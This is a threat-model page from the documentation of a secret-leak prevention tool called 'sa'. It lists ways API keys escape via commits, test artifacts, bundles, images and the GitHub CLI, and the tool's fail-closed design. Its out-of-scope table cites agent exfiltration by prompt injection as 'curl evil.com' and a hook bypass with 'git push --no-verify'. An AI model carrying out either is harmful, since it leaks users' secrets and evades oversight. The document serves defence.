# Threat model

## Assets

Your API keys, tokens and service passwords (OpenAI, Anthropic, GitHub, Stripe, AWS, databases…).

## What "leaked" means

A key is **leaked** once it reaches a place where other people (or the public) can read it: a GitHub repo, JavaScript served to browsers, a pushed Docker image, deploy configuration, a published package, a PR/issue/gist.

A key on your machine, in `.env`, or in an agent's context is **not** considered leaked (see D5 in [decisions.md](decisions.md)).

## Defended against

v0.1 covers **T1, T2, T6, T8** (the Git/GitHub exit). T3, T4, T5, T7 arrive in v0.2.

| # | Scenario | Example |
|---|---|---|
| T1 | An agent accidentally sends a key out | Commits `.env`, hardcodes a key and pushes, writes a key into a workflow |
| T2 | Test artifacts contain a key and get committed | HTTP cassettes storing the `Authorization` header, snapshots, logs, coverage |
| T3 | A secret key gets bundled into the frontend | `VITE_OPENAI_API_KEY`, `NEXT_PUBLIC_…` holding a secret key; a key inside `dist/` or a source map |
| T4 | A key gets baked into a Docker image | `ENV API_KEY=…`, `COPY .env`, missing `.dockerignore` |
| T5 | A key sits in deploy / infrastructure config | Kubernetes manifests, Helm values, `terraform.tfstate`, CI files |
| T6 | A key goes out through the GitHub CLI | Contents of `gh pr create`, `gh issue`, `gh gist create` |
| T7 | A published package includes secret files | `npm publish` bundling `.env` |
| T8 | A human (not the agent) does any of the above | The global git hook also applies to manual work |

## Not defended against (out of scope, stated openly)

| Scenario | Note |
|---|---|
| An agent reading keys on the machine | Accepted (D5). Keys will pass through the model provider and remain in local transcripts |
| An agent deliberately sending a key over the network (prompt injection, `curl evil.com`) | v0.1 does not control network traffic. Limit the damage with spend-capped keys and rotation |
| A **human** deliberately skipping hooks: `git push --no-verify` | Users have full control of their own machine. Agents are blocked from using `--no-verify` (see [exits.md](exits.md)) |
| Env variables set in a deploy platform's dashboard | `sa` can't see dashboards; it only warns based on public variable names in the source |
| Malware with elevated privileges on the machine | Out of scope |

## Safety principles for `sa` itself

- **Fail-closed:** if a hook errors, times out, or can't find the binary, it **blocks** rather than allowing.
- Hooks call the binary by **absolute path**, never via PATH (macOS ships a built-in `/usr/sbin/sa` with the same name).
- v0.1: the vault **contains no key values**, only SHA-256 fingerprints (D14), lives outside every repo, with `600` permissions. Leaking the vault file leaks no keys. Only keys of 16+ characters are accepted, because short values could be guessed back from their fingerprint.
- The agent has no command it could use to bypass checks: false positives are marked only in the web UI (D16).
- The web UI listens only on `127.0.0.1`, uses a session token, and checks Host/Origin.
- No telemetry.
